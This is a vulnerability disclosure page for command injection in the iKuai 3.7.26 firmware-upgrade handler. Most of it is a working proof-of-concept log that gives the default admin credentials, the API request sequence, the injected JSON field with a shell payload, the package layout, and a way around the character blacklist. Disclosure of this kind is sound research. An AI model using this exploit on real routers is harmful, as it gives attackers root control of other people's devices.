# iKuaiOS 3.7.26 — upgrade package JSON injection RCE (CAN-2026-2044057)

**MITRE CAN:** CAN-2026-2044057
**Evidence date:** 2026-12-10 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

## Description (as submitted to MITRE)

iKuaiOS 3.7.26 Build202609111743: the firmware-upgrade import handler decodes an attacker-supplied package and feeds its parse_file JSON into execution paths without validation — JSON injection leading to authenticated-admin RCE. Runtime PoC executed against the official build; full request/response captures included. Vendor notified 2026-11-19 (ik_ae@ikuai8.com).

---

## Runtime PoC evidence

```
iKuai 3.7.26 Build202609111743 — 升级包 header JSON 注入 → root RCE — 运行时证据
================================================================================
采集时间：2026-11-19 00:36 UTC（本地 QEMU 靶机，非第三方资产）
靶机：http://192.168.215.2:19080  (guest: iKuai 3.7.26 Build202609111743, x86_64)
账号：admin/admin（出厂默认 md5=21232f297a57a5a743894a0e4a801fc3）
版本核对：POST /Action/call {"func_name":"upgrade","action":"show","param":{"TYPE":"data"}}
  -> {"system_ver":"3.7.26","build_date":"202609111743","bootguide":"hd",...}

===== 三态差分（同一会话，一次性 marker m_7c41d2.txt）=====

--- S0 基线：marker 不存在 ---
GET /m_7c41d2.txt
404 <html><head><title>404 Not Found</title></head>...Nginx...

--- S1 干净包（无注入，格式合法）---
POST /Action/call {"func_name":"upgrade","action":"clean_file","param":{}}
  -> {"Result":30000,"ErrMsg":"Success"}
POST /Action/upload  (multipart field=v3.bin, 131 字节合法固件)
  -> {"Result":10000,"ErrMsg":"Success"}
POST /Action/call {"func_name":"upgrade","action":"parse_file","param":{"filename":"v3.bin"}}
  -> {"Result":30000,"ErrMsg":"Success"}
POST /Action/call {"func_name":"upgrade","action":"show","param":{"TYPE":"fileinfo"}}
  -> {"Result":30000,"ErrMsg":"Success","Data":{"fileinfo":{
       "firmware_type":2,"firmwarename":"","version":"3.7.26","length":131,
       "timestamp":0,"md5sum":"06d3037c2e4312e0a827cab1bd37e1f5",
       "sha256sum":"e5b5267f9eafdb706100da046c435e88c59622e5b45766f3ebcb63b387efd8b8"}}}
GET /m_7c41d2.txt
404 <html>...Nginx...</html>          <-- 干净包不产生任何执行

--- S2 注入包（fw_inj4.bin, 212 字节）---
POST /Action/call clean_file  -> {"Result":30000,"ErrMsg":"Success"}
POST /Action/upload (field=v4.bin) -> {"Result":10000,"ErrMsg":"Success"}
POST /Action/call parse_file {"filename":"v4.bin"}
  -> {"Result":30000,"ErrMsg":"Success"}
POST /Action/call show {"TYPE":"fileinfo"}
  -> {"Result":30000,"ErrMsg":"Success","Data":{"fileinfo":{
       "firmware_type":2,"firmwarename":"","version":"3.7.26","length":212,
       "timestamp":0,"md5sum":"c9d7f0493a7272b079184f191cd73ba9",
       "sha256sum":"823097adab208bbe15e2a32b6038309f88975925f9ea1fc2d49b83e36abc08ce"}}}
GET /m_7c41d2.txt
200 uid=0(root) gid=0(root) groups=0(root)
    Linux iKuai 5.10.194 #0 SMP Mon Dec 13 10:43:05 2021 x86_64 GNU/Linux
    drwxrwxr-x    8 root     root          1024 Nov 18 23:36 /usr/ikuai/www
    Wed Nov 18 23:36:08 UTC 2026

--- 另一次独立验证（早前一轮，marker=pwn.txt）---
GET /pwn.txt -> 200 uid=0(root) gid=0(root) groups=0(root)

===== 注入包构造参数 =====
header_info.json（gunzip 后原文）：
{"firmwareid":"20001","md5":"761227800aa98d0849c755c66994d15d",
 "sha256":"5bdd442463a30c426267279776d40083","length":"8",
 "version":"3.7.26",
 "p":"\";(id;uname -a;cat /etc/ikuai/version 2>/dev/null;ls -ld /usr/ikuai/www;date)>/usr/ikuai/www/m_7c41d2.txt;#\""}
body: "BODYDATA" (8 字节)
文件布局：[4B BE headlen=200][raw deflate][4B LE crc32][4B LE jsonlen][body]
sha256 只比较前 32 字符；md5/length 与 body 自洽。

===== 关键代码（RAM carve, 靶机运行态）=====
生成 fileinfo（未转义）：
  lua -e 'cjson = require "cjson" f=io.open("'$UPDATE_DIR/header_info.json'") for k,v in pairs(cjson.decode(f:read("*a"))) do print(k.."=".."\""..v.."\"") end' >$UPDATE_DIR/fileinfo
触发 source（root）：
  __show_fileinfo() { ... if . $UPDATE_DIR/fileinfo >/dev/null 2>&1 ;then ... }

===== 网络层守卫对照（为什么必须走升级包）=====
同参数直接注入（如 simple_qos）会被框架全局黑名单拦截：
  POST /Action/call {"func_name":"simple_qos","action":"add","param":{...,"ip_addr":"1.1.1.1;id"}}
  -> {"Result":10013,"ErrMsg":"Invalid characters"}
升级包路径的载荷位于压缩二进制中，不经过参数检查。
```
